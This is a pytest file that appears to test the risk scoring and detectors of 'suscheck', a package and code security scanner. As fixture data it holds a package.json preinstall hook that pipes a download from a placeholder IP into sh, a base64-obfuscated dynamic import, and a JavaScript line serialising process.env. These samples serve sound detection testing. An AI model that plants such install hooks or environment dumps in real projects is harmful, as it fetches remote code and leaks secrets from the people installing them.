"""Scoring calibration regressions: each test pins one way the PRI score used to be wrong."""

from __future__ import annotations

import json

from suscheck.core.finding import Finding, FindingType, Severity
from suscheck.core.risk_aggregator import RiskAggregator
from suscheck.modules.code.layer1.plugin_loader import detect_plugins
from suscheck.modules.code.scanner import CodeScanner


def _f(fid, ftype, sev=Severity.HIGH, path="/w/proj/src/app.py", line=1, conf=0.8):
    return Finding(module="t", finding_id=fid, title=fid, description="", severity=sev,
                   finding_type=ftype, confidence=conf, file_path=path, line_number=line)


def test_folder_names_above_the_scan_root_do_not_discount_findings() -> None:
    """A project kept under ~/examples/ or /srv/test/ is still production code."""
    findings = [_f("FUNC-EXEC-0001", FindingType.SUSPICIOUS_BEHAVIOR, path="/home/u/examples/proj/app.py")]
    inside = RiskAggregator("DIRECTORY", scan_root="/home/u/examples/proj").calculate(findings).score
    findings_in_tests = [_f("FUNC-EXEC-0001", FindingType.SUSPICIOUS_BEHAVIOR, path="/home/u/proj/tests/t.py")]
    discounted = RiskAggregator("DIRECTORY", scan_root="/home/u/proj").calculate(findings_in_tests).score
    assert inside > discounted > 0


def test_root_is_inferred_from_findings_when_not_given() -> None:
    findings = [
        _f("FUNC-EXEC-0001", FindingType.SUSPICIOUS_BEHAVIOR, path="/srv/test/proj/a.py"),
        _f("FUNC-EVAL-0002", FindingType.SUSPICIOUS_BEHAVIOR, path="/srv/test/proj/b.py"),
    ]
    rooted = RiskAggregator("DIRECTORY", scan_root="/srv/test/proj").calculate(findings).score
    assert RiskAggregator("DIRECTORY").calculate(findings).score == rooted


def test_plain_url_plus_subprocess_is_not_a_staged_attack() -> None:
    findings = [
        _f("NET-URL-0003", FindingType.NETWORK_INDICATOR, Severity.LOW, line=3),
        _f("FUNC-PY-SUBPROCESS-0010", FindingType.SUSPICIOUS_BEHAVIOR, line=10),
    ]
    assert not any("Staged Attack" in line for line in RiskAggregator().calculate(findings).breakdown)


def test_public_ip_plus_execution_is_a_staged_attack() -> None:
    findings = [
        _f("NET-IPV4-0003", FindingType.NETWORK_INDICATOR, Severity.LOW, line=3),
        _f("FUNC-PY-SUBPROCESS-0010", FindingType.SUSPICIOUS_BEHAVIOR, line=10),
    ]
    assert any("Staged Attack" in line for line in RiskAggregator().calculate(findings).breakdown)


def test_env_harvest_plus_any_url_is_still_exfiltration() -> None:
    findings = [
        _f("NET-URL-0003", FindingType.NETWORK_INDICATOR, Severity.LOW, line=3),
        _f("EXFIL-PY-ENV-DUMP-0010", FindingType.DATA_EXFILTRATION, line=10),
    ]
    assert any("Credential Exfiltration" in line for line in RiskAggregator().calculate(findings).breakdown)


def test_benign_install_script_is_not_execution_evidence() -> None:
    findings = [
        _f("NPM-INSTALL-POSTINSTALL", FindingType.INSTALL_SCRIPT_RISK, Severity.LOW, path="/p/package.json", line=0),
        _f("NET-IPV4-0004", FindingType.NETWORK_INDICATOR, Severity.LOW, path="/p/package.json", line=4),
    ]
    assert not any("Staged Attack" in line for line in RiskAggregator("PACKAGE").calculate(findings).breakdown)


def test_local_package_json_install_hooks_are_scanned(tmp_path) -> None:
    pj = tmp_path / "package.json"
    pj.write_text(json.dumps({"name": "x", "scripts": {"preinstall": "curl -s http://1.2.3.4/a | sh"}}))
    ids = {f.finding_id for f in CodeScanner().scan_file(str(pj), "json").findings}
    assert "NPM-INSTALL-PREINSTALL" in ids


def test_decoded_dynamic_import_is_flagged() -> None:
    code = '_m = importlib.import_module(base64.b64decode("b3M=").decode())\n'
    assert any(f.finding_id.startswith("OBF-PY-DECODED-IMPORT") for f in detect_plugins(code, "setup.py", "python"))
    assert not detect_plugins_ids("importlib.import_module(name)\n")


def detect_plugins_ids(code: str) -> set[str]:
    return {f.finding_id.rsplit("-", 1)[0] for f in detect_plugins(code, "a.py", "python")} & {"OBF-PY-DECODED-IMPORT"}


def test_js_env_serialisation_is_flagged_but_env_passthrough_is_not() -> None:
    def ids(code):
        return {f.finding_id.rsplit("-", 1)[0] for f in detect_plugins(code, "a.js", "javascript")}

    assert "EXFIL-JS-ENV-DUMP" in ids("const d = JSON.stringify({ env: process.env, host });")
    assert "EXFIL-JS-ENV-DUMP" not in ids("spawn(cmd, args, { env: process.env });")
    assert "EXFIL-JS-ENV-DUMP" not in ids("log(JSON.stringify(process.env.NODE_ENV));")


def test_many_low_signals_are_capped() -> None:
    findings = [_f(f"RULE{i}-0001", FindingType.NETWORK_INDICATOR, Severity.LOW, line=i, conf=1.0) for i in range(30)]
    assert RiskAggregator().calculate(findings).score <= 8


def test_test_fixtures_alone_cannot_reach_hold() -> None:
    findings = [
        _f(f"LEAK-PRIVATE-KEY-{i:04d}", FindingType.SECRET_EXPOSURE, Severity.CRITICAL, path=f"/r/tests/certs/k{i}.key", line=i, conf=1.0)
        for i in range(20)
    ]
    assert RiskAggregator("PACKAGE", scan_root="/r").calculate(findings).score <= 15


def test_caps_never_hide_shipped_high_findings() -> None:
    noise = [_f(f"RULE{i}-0001", FindingType.NETWORK_INDICATOR, Severity.LOW, line=i) for i in range(30)]
    payload = [_f("FUNC-EVAL-0099", FindingType.SUSPICIOUS_BEHAVIOR, Severity.CRITICAL, line=99, conf=1.0)]
    assert RiskAggregator().calculate(noise + payload).score >= RiskAggregator().calculate(payload).score + 1
